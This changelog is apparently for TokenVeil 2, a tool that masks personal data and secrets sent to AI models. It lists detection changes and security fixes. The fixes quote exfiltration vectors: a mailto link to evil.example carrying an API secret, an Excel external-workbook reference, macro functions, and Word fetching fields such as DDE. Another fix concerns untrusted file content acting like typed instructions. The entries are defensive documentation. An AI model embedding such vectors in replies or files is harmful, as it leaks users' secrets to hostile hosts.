# Changelog

All notable changes are written here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project follows [Semantic Versioning](https://semver.org/).

## Unreleased

### Changed

- Dependencies: argon2 0.6, chacha20poly1305 0.11, sha2 0.11, base64 0.23, tokenizers 0.23, fancy-regex 0.17 and criterion 0.8; in the web interface, vitest 5, jsdom 31 and Playwright 1.66. Passwords hashed and columns encrypted by 2.0.0 stay readable, and tests now hold a sample of each. Detection gives exactly the same result as before on the 400 texts of the blind set.
- Dependabot proposes each major update on its own, keeps Node on LTS releases, and leaves TypeScript 7 aside until svelte-check accepts it.

### Fixed

- In a shared conversation, a message sent at the very moment a reply appears waits for the end of that reply instead of being refused with `reply_in_progress`.

## 2.0.0 (2026-12-22)

TokenVeil 2 is a new program, written in Rust, that replaces the Python application of versions 0.x. It is free under Apache 2.0, with no licence key, no user limit and a single edition. The data of a 0.x instance is not migrated: start a new instance next to the old one. What follows lists everything that changed while it was written.

### Added

- A file joins a message of any conversation, in a project or not (`POST /api/files/extract`, feature `chat_files`): its text is read by the isolated reader with the limits of project files, and what was not read in it is shown before sending. Nothing of the file is kept.

### Changed

- Detection: accounts in paths of account folders, with or without a final slash: WebDAV (`dav/files`, `uploads`, `trashbin`, `versions`, `calendars`, `addressbooks`, `principals/users`), `/var/spool/cron`, `/var/spool/mail`, `~name/`, `/u/name` and `/@name` of forges. Generic names (`root`, `admin`, `Public`, `All Users`, `www-data`) stay readable.
- Detection: names made up by players (`xKrovex92`, `Lou_Bitz`, `DjMarvoz`) are accounts when a notification or a message tells what they do to you ("a accepté ton échange", "te défie", "Échange avec", "gave 🔥 to") or gives the score of a match.
- Detection: made-up names are accounts in the notifications of other apps too (Discord, Slack, GitHub, GitLab, Jira, Steam, Twitch, forums), in English, French, German, Spanish, Italian, Dutch and Portuguese: "mentioned you", "hat dich erwähnt", "te ha mencionado", "ti ha menzionato", "heeft je genoemd", "mencionou você", "opened pull request", "Reply from", "Neue Nachricht von". A capitalised `@Marta_dev` is an account.
- Detection: the list of artists now holds singers, DJs, musicians and bands of Wikidata, and known songs and albums stay readable before their artist ("Djadja · Aya Nakamura"). "concert avec Justice" keeps the band readable in a text about music.
- Detection: artists stay readable in a text about music when it credits them ("« Get Lucky » de Daft Punk", "feat. Ninho", "l'album de Damso", "Intégrale : Orelsan", "Titre · Artiste") or when they are in a list of rappers from Wikidata (CC0); a player of the same text and any business keep their mask.

- Detection: public names (companies, works, museums, public figures) and places of the map (towns from 10 000 people, rivers, castles) come from Wikidata (CC0) and are left in clear when nothing around them speaks of business; a place stays masked as soon as the text names somebody. Homonymous customers are tested.
- Detection: numbers in fields named after a party (`org=`, `tenant_id`), numbers of seven digits or more that start with 0, "numéro <noun> est le N", codes told "still" or "toujours", columns of `~/.pgpass`, debtors ("X doit encore deux loyers").

### Removed

- The old "Fichiers" page and the feature `file_jobs`, which this server never offered (its empty table stays in the database): files masked for an AI used elsewhere are under "Copier ailleurs" (`#/share`). The dead routes of the page (`/api/file-anon/jobs`, `/api/files/preview`, `/api/files/redact`) and their texts are gone.

### Fixed

- Detection: a first name followed by a surname that is also a region or a firm ("Contrat avec Aline Aubrac", "Irène Izoard", "Validé par Elsa Estrade") stays a person, so the AI is not told a person is a company or a place. A legal form next to it ("Aubrac SAS", "Aline Aubrac SARL") keeps it a company.

### Security

- Large analyses take turns: from 128 KiB of text never analysed before, in a chat, a file or through the gateway, an analysis waits for one of a few places shared by the whole server (one for four processors, between one and four; settings `heavy_analyses` and `heavy_analysis_bytes`). After a minute, or when too many wait already, the request is refused with 503 `server_busy` and `Retry-After`, and nothing is analysed or sent. Before, one account sending large dense texts in parallel took every processor for minutes and pushed the server past 3 GB. Memory: 2 GB at least, 3 GB recommended.
- Chat page: the address of a link keeps its tokens whatever its scheme, `mailto:` and `tel:` included; only the visible text of the link shows the values. Before, a reply such as `[reply](mailto:x@evil.example?body=<API_SECRET_1>)` prepared in one click a mail to a hostile address with the real value in it.
- An Excel file that comes back from an AI: the old macro functions `EVALUATE`, `CALL` and `REGISTER` (`REGISTER.ID`), and a reference to another workbook by its address (`'https://x.example/[b.xlsx]Sheet1'!A1`, `[b.xlsx]Sheet1!A1`), are dropped like `WEBSERVICE`, keeping their last result. A value put back in them would have left when Excel opened the file.
- Masked copies: the name of a typeface (`w:rFonts`, the font table, `w:sym`, the fonts of an Excel style or of a rich cell, `typeface` in slides, charts and themes) that holds a value the session knows becomes `Arial`, the same in every part. It stayed as it was, even when the same value was masked in the body. Font names are searched for known values only, never read by the engine.
- A Word file that comes back from an AI: a field that fetches (`INCLUDEPICTURE`, `INCLUDETEXT`, `DDE`...) and takes its address in pieces is emptied. Written over two paragraphs, the address got its values back; given by a `REF` or a `STYLEREF` to a text of the page, it was that text. Word would then have sent the values to the address when opening the file.
- A session of the public API (`POST /api/v1/anonymize`) answers only to the account that opened it, on every route. Before, a colleague who held its `session_id` restored its values with `POST /api/mapping-share/translate` or `/api/mapping-share/restore-file`, like a share.
- Deleting an account now deletes the mappings that the gateway and the editor extension kept for it. They were stored under the user name alone: another person given the same user name later restored the tokens of the conversations of the first one. The sessions of the gateway are now named `gateway/<user>/<id>` instead of `gw-<id>`; a conversation open through the gateway during the update starts a new mapping.
- Gateway: a text shaped like the billing header of Claude Code (`x-anthropic-billing-header: cc_…=…;`) is only left as it is where the client software writes it, in a text block of the system prompt. Anywhere else (a message, the result of a tool, a nested object) it is analysed and masked like any text: before, a secret printed in that shape by a command left in clear.
- A file in a message never has the rights of a typed text, whatever its header says: connectors ask before acting on it and the memory takes nothing from it. The server recognises the lines it read itself, so a header left out, changed or typed by hand changes nothing, and the judgement is stored with the message.

